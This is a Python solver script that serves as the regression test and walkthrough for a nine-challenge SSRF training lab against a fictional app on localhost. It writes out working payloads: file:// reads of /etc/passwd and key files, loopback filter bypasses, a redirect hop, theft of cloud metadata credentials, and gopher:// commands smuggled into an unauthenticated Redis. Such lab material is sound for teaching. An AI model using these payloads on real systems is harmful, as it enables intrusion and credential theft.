#!/usr/bin/env python3
"""Solves every challenge of the SSRF lab the intended way, over HTTP only.

    python3 labs/ssrf/tests/solve.py                  # all nine
    python3 labs/ssrf/tests/solve.py feeds partners   # only these

It is the lab's regression test and, read top to bottom, a compact walkthrough. Spoilers.
"""
import json
import os
import re
import socket
import sys
import time
import urllib.parse

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "tests"))
from labkit import Client, FLAG_RE  # noqa: E402

LAB = "ssrf"
APP = os.environ.get("SSRF_APP_URL", "http://127.0.0.1:8150")
EXPLOIT = os.environ.get("SSRF_EXPLOIT_URL", "http://localhost:8151")
URLS = [APP, EXPLOIT]

web = Client(APP)


def need(condition, message):
    if not condition:
        raise AssertionError(message)


def tool(name, url):
    """Give `url` to one of Dogear's tools and return the page it answers with."""
    return web.post("/" + name, {"url": url})


def flag_in(reply, what):
    found = FLAG_RE.search(reply.text if hasattr(reply, "text") else reply)
    need(found, "no flag came back for %s" % what)
    return found.group(0)


# 1 ---------------------------------------------------------------------------------------
def preview():
    """Save a link fetches anything. The health page says what else runs on this machine."""
    health = web.get("/health").text
    wiki = re.search(r"staff-wiki\s+ok\s+(\S+)", health)
    need(wiki, "the health page should list the internal services")
    return flag_in(tool("save", wiki.group(1) + "/"), "preview")


# 2 ---------------------------------------------------------------------------------------
def file():
    """The importer accepts any scheme curl knows, file:// included."""
    need("root:x:0:0" in tool("import", "file:///etc/passwd").text, "file:// should read local files")
    return flag_in(tool("import", "file:///etc/dogear/import.key"), "file")


# 3 ---------------------------------------------------------------------------------------
def reader():
    """A list of forbidden names. 127.0.0.1 has many other spellings."""
    need("not for this machine" in tool("reader", "http://127.0.0.1:8156/").text, "the obvious address should be refused")
    need("not for this machine" in tool("reader", "http://localhost:8156/").text, "localhost should be refused")
    decimal = flag_in(tool("reader", "http://2130706433:8156/"), "reader, decimal")
    short = flag_in(tool("reader", "http://127.1:8156/"), "reader, short form")
    need(decimal == short, "both spellings should reach the same service")
    return short


# 4 ---------------------------------------------------------------------------------------
def avatar():
    """The address must START with the image host. Before an @, a host is only a user name."""
    need("have to come from" in tool("avatar", "http://127.0.0.1:8157/").text, "other hosts should be refused")
    return flag_in(tool("avatar", "http://cdn.dogear.test@127.0.0.1:8157/"), "avatar")


# 5 ---------------------------------------------------------------------------------------
def feeds():
    """The name is resolved and checked properly. The redirect that comes back is not."""
    for inside in ("http://127.0.0.1:8158/", "http://2130706433:8158/", "http://127.1:8158/", "http://[::1]:8158/"):
        need("somewhere private" in tool("feeds", inside).text, "%s should be refused" % inside)
    server = Client(EXPLOIT)
    saved = server.post("/_/save", {"path": "/hop", "status": "302", "body": "",
                                    "headers": "Location: http://127.0.0.1:8158/"}, headers={"Accept": "application/json"}).json()
    need(saved.get("ok"), "could not store the redirect on the exploit server")
    return flag_in(tool("feeds", EXPLOIT + "/hop"), "feeds")


# 6 ---------------------------------------------------------------------------------------
def hooks():
    """Blind: nothing comes back. But the request itself carries something."""
    server = Client(EXPLOIT)
    server.post("/_/clear", headers={"Accept": "application/json"})
    answer = tool("hooks", EXPLOIT + "/x/hook")
    need("Delivered" in answer.text and "FLAG{" not in answer.text, "the page should only say that the event was delivered")
    for hit in server.get("/_/state.json").json()["hits"]:
        if hit["uri"] == "/x/hook":
            headers = {name.lower(): value for name, value in hit["headers"].items()}
            return flag_in(headers.get("authorization", ""), "hooks")
    raise AssertionError("the test event never reached the exploit server")


# 7 ---------------------------------------------------------------------------------------
def imageproxy():
    """Loopback and the private ranges are refused. The cloud's metadata address is in neither."""
    need(web.get("/img", {"url": "http://127.0.0.1:8155/"}).status == 400, "loopback should be refused")
    need(web.get("/img", {"url": "http://2130706433:8155/"}).status == 400, "loopback in decimal should be refused")
    base = "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
    role = web.get("/img", {"url": base}).text.strip()
    need(re.fullmatch(r"[a-z-]+", role), "the metadata service should name the instance role, got %r" % role[:80])
    keys = json.loads(web.get("/img", {"url": base + role}).text)
    return flag_in(keys["SecretAccessKey"], "imageproxy")


# 8 ---------------------------------------------------------------------------------------
def legacy():
    """dict:// and gopher:// speak to anything that listens. Redis listens, and asks for no password."""
    need("not on this machine" in tool("legacy", "dict://127.0.0.1:6379/INFO").text, "the obvious address should be refused")
    need("web port" in tool("legacy", "gopher://127.1:8155/_GET%20/%20HTTP/1.0%0D%0A%0D%0A").text, "web ports should be refused")
    listing = tool("legacy", "dict://127.1:6379/KEYS%20*").text
    need("dogear:mailer:password" in listing, "KEYS * should list the cache")
    # dict:// turns every colon of the command into a space, so this key cannot be asked for that way
    need("FLAG{" not in tool("legacy", "dict://127.1:6379/GET%20dogear:mailer:password").text, "dict:// should mangle the key")
    # gopher:// sends exactly the bytes after the underscore
    return flag_in(tool("legacy", "gopher://127.1:6379/_GET%20dogear%3Amailer%3Apassword%0D%0AQUIT%0D%0A"), "legacy")


# 9 ---------------------------------------------------------------------------------------
def partners():
    """Only this site, checked exactly, and redirects are followed. This site redirects to order."""
    need("nowhere else" in tool("partners", "http://127.0.0.1:8159/").text, "other ports should be refused")
    need("nowhere else" in tool("partners", APP + "@127.0.0.1:8159/").text, "the @ trick should be refused here")
    through = lambda inside: tool("partners", APP + "/out?to=" + urllib.parse.quote(inside, safe=""))
    index = through("http://127.0.0.1:8159/").text
    need("/v1/token" in index, "the deploy API should list its endpoints")
    token = re.search(r"&quot;token&quot;:\s*&quot;([0-9a-f]+)&quot;", through("http://127.0.0.1:8159/v1/token").text)
    need(token, "no token came back from the deploy API")
    return flag_in(through("http://127.0.0.1:8159/v1/backup/latest?token=" + token.group(1)), "partners")


CHALLENGES = [
    ("preview", preview), ("file", file), ("reader", reader), ("avatar", avatar), ("feeds", feeds),
    ("hooks", hooks), ("imageproxy", imageproxy), ("legacy", legacy), ("partners", partners),
]


# What must NOT work: each internal service answers one component, and files have owners.
def isolation():
    problems = []
    for name, inside in (("render farm", "http://127.0.0.1:8156/"), ("picture store", "http://127.0.0.1:8157/"),
                         ("feed worker", "http://127.0.0.1:8158/"), ("deploy API", "http://127.0.0.1:8159/v1/token"),
                         ("metadata", "http://169.254.169.254/latest/meta-data/iam/security-credentials/dogear-imageproxy")):
        if "FLAG{" in tool("save", inside).text or '"token"' in tool("save", inside).text:
            problems.append("Save a link can read the %s" % name)
    files = ["/etc/dogear-intra/flags.json", "/var/lib/websec/seed/preview"]
    if not os.environ.get("WEBSEC_HARNESS"):
        files.append("/run/websec/registry/ssrf.app.json")
    for path in files:
        if "FLAG{" in tool("import", "file://" + path).text or "hashes" in tool("import", "file://" + path).text:
            problems.append("the importer can read %s" % path)
    if not os.environ.get("WEBSEC_HARNESS"):
        for port in (8154, 8155, 8159, 6379):
            probe = socket.socket()
            probe.settimeout(2)
            try:
                probe.connect(("127.0.0.1", port))
                problems.append("internal port %d is reachable from outside the lab" % port)
            except OSError:
                pass
            finally:
                probe.close()
    return problems


def solve_all(only=None):
    """Returns (challenge, flag, seconds, error) rows, plus one row per isolation problem."""
    results = []
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        started = time.monotonic()
        try:
            flag = solver()
            error = None if flag and FLAG_RE.fullmatch(flag) else "no flag came back"
        except Exception as problem:  # noqa: BLE001
            flag, error = None, "%s: %s" % (type(problem).__name__, problem)
        results.append((slug, flag, time.monotonic() - started, error))
    if not only:
        try:
            problems = isolation()
        except Exception as problem:  # noqa: BLE001
            problems = ["%s: %s" % (type(problem).__name__, problem)]
        results += [("isolation", None, 0.0, problem) for problem in problems]
    return results


if __name__ == "__main__":
    failed = 0
    for slug, flag, seconds, error in solve_all(set(sys.argv[1:])):
        if error:
            failed += 1
        print("%-4s %-14s %5.1fs  %s" % ("FAIL" if error else "ok", slug, seconds, error or flag or ""))
    sys.exit(1 if failed else 0)
